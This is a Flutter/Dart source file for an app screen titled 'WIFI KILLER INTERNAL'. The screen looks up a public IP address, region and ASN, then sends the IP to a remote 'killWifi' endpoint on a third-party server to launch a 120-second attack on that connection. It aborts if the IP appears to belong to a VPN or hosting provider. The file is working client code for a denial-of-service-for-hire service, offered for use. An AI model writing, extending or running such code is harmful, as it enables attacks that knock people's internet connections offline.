import 'api.dart';
import 'dart:convert';
import 'package:flutter/material.dart';
import 'package:http/http.dart' as http;
import 'theme/neo.dart';

class WifiInternalPage extends StatefulWidget {
  final String sessionKey;
  const WifiInternalPage({super.key, required this.sessionKey});

  @override
  State<WifiInternalPage> createState() => _WifiInternalPageState();
}

class _WifiInternalPageState extends State<WifiInternalPage> {
  String publicIp = "-";
  String region = "-";
  String asn = "-";
  bool isVpn = false;
  bool isLoading = true;
  bool isAttacking = false;

  @override
  void initState() {
    super.initState();
    _loadPublicInfo();
  }

  Future<void> _loadPublicInfo() async {
    setState(() => isLoading = true);
    try {
      final ipRes = await http.get(Uri.parse("https://api.ipify.org?format=json"));
      final ipJson = jsonDecode(ipRes.body);
      final ip = ipJson['ip'];

      final infoRes = await http.get(Uri.parse("http://ip-api.com/json/$ip?fields=as,regionName,status,query"));
      final info = jsonDecode(infoRes.body);

      final asnRaw = (info['as'] as String).toLowerCase();
      final isBlockedAsn = asnRaw.contains("vpn") ||
          asnRaw.contains("cloud") ||
          asnRaw.contains("digitalocean") ||
          asnRaw.contains("aws") ||
          asnRaw.contains("google");

      setState(() {
        publicIp = ip;
        region = info['regionName'] ?? "-";
        asn = info['as'] ?? "-";
        isVpn = isBlockedAsn;
        isLoading = false;
      });
    } catch (e) {
      setState(() {
        publicIp = region = asn = "Error";
        isLoading = false;
      });
    }
  }

  Future<void> _attackTarget() async {
    setState(() => isAttacking = true);
    final url = Uri.parse(
        "http://lann-china.pteroq.biz.id:2996/killWifi?key=${widget.sessionKey}&target=$publicIp&duration=120");
    try {
      final res = await http.get(url);
      if (res.statusCode == 200) {
        _showAlert("Attack Sent", "WiFi attack sent to $publicIp");
      } else {
        _showAlert("Failed", "Server rejected request.");
      }
    } catch (e) {
      _showAlert("Error", "Network error: $e");
    } finally {
      setState(() => isAttacking = false);
    }
  }

  void _showAlert(String title, String message) {
    showDialog(
      context: context,
      builder: (_) => Dialog(
        backgroundColor: Colors.transparent,
        insetPadding: const EdgeInsets.symmetric(horizontal: 28),
        child: NeoCard(
          color: Neo.white,
          borderColor: Neo.cyan,
          shadowOffset: 8,
          padding: const EdgeInsets.all(24),
          child: Column(mainAxisSize: MainAxisSize.min, children: [
            Container(
              width: 48, height: 48,
              decoration: BoxDecoration(
                shape: BoxShape.circle, color: Neo.cyan,
                border: Border.all(color: Neo.black, width: 3),
              ),
              child: const Icon(Icons.info_rounded, color: Neo.white, size: 24),
            ),
            const SizedBox(height: 14),
            Text(title.toUpperCase(), style: const TextStyle(
                color: Neo.black, fontSize: 16, fontWeight: FontWeight.w900, letterSpacing: 1)),
            const SizedBox(height: 8),
            Text(message, textAlign: TextAlign.center,
                style: const TextStyle(color: Neo.textMuted, fontSize: 13, height: 1.5)),
            const SizedBox(height: 20),
            NeoButton(label: 'OK', color: Neo.cyan, onPressed: () => Navigator.pop(context)),
          ]),
        ),
      ),
    );
  }

  Widget _infoCard(String title, String value, IconData icon) {
    return NeoCard(
      borderColor: Neo.cyan,
      padding: const EdgeInsets.symmetric(horizontal: 16, vertical: 14),
      child: Row(children: [
        Container(
          width: 40, height: 40,
          decoration: BoxDecoration(
            color: Neo.cyan, borderRadius: BorderRadius.circular(8),
            border: Border.all(color: Neo.black, width: 2),
          ),
          child: Icon(icon, color: Neo.white, size: 18),
        ),
        const SizedBox(width: 14),
        Expanded(child: Column(
            crossAxisAlignment: CrossAxisAlignment.start, children: [
          Text(title, style: const TextStyle(
              color: Neo.black, fontSize: 13, fontWeight: FontWeight.w900, letterSpacing: 0.8)),
          const SizedBox(height: 2),
          Text(value, style: const TextStyle(color: Neo.textMuted, fontSize: 14, fontFamily: 'monospace')),
        ])),
      ]),
    );
  }

  @override
  Widget build(BuildContext context) {
    return Scaffold(
      backgroundColor: Neo.bg,
      appBar: AppBar(
        backgroundColor: Neo.bg,
        surfaceTintColor: Colors.transparent,
        elevation: 0,
        leading: IconButton(
          icon: Container(
            padding: const EdgeInsets.all(6),
            decoration: BoxDecoration(
              color: Neo.white, borderRadius: BorderRadius.circular(10),
              border: Border.all(color: Neo.black, width: 2.5),
              boxShadow: Neo.shadow(offset: 3),
            ),
            child: const Icon(Icons.arrow_back_rounded, color: Neo.black, size: 20),
          ),
          onPressed: () => Navigator.pop(context),
        ),
        title: const Text('WIFI KILLER INTERNAL', style: TextStyle(
            color: Neo.black, fontSize: 16, fontWeight: FontWeight.w900, letterSpacing: 1.2)),
      ),
      body: Padding(
        padding: const EdgeInsets.all(16),
        child: isLoading
            ? const Center(child: CircularProgressIndicator(color: Neo.black, strokeWidth: 3))
            : Column(
                crossAxisAlignment: CrossAxisAlignment.stretch,
                children: [
                  const Text('SYSTEM INFORMATION', style: TextStyle(
                      fontSize: 18, color: Neo.black, fontWeight: FontWeight.w900, letterSpacing: 1)),
                  const SizedBox(height: 16),
                  _infoCard("IP Address", publicIp, Icons.language_rounded),
                  const SizedBox(height: 10),
                  _infoCard("Region", region, Icons.map_rounded),
                  const SizedBox(height: 10),
                  _infoCard("ASN", asn, Icons.storage_rounded),
                  const SizedBox(height: 24),
                  if (isVpn)
                    NeoCard(
                      color: Neo.orange.withOpacity(0.06),
                      borderColor: Neo.orange,
                      padding: const EdgeInsets.all(16),
                      child: const Row(children: [
                        Icon(Icons.warning_amber_rounded, color: Neo.orange, size: 18),
                        SizedBox(width: 10),
                        Expanded(child: Text(
                          "Target berasal dari VPN/Hosting.\nSerangan dibatalkan.",
                          style: TextStyle(color: Neo.textMuted, fontSize: 13, height: 1.5),
                        )),
                      ]),
                    ),
                  if (!isVpn)
                    NeoButton(
                      label: isAttacking ? 'ATTACKING...' : 'START KILL',
                      icon: Icons.wifi_off_rounded,
                      color: isAttacking ? Neo.cream : Neo.red,
                      textColor: isAttacking ? Neo.textMuted : Neo.white,
                      onPressed: isAttacking ? null : _attackTarget,
                    ),
                ],
              ),
      ),
    );
  }
}
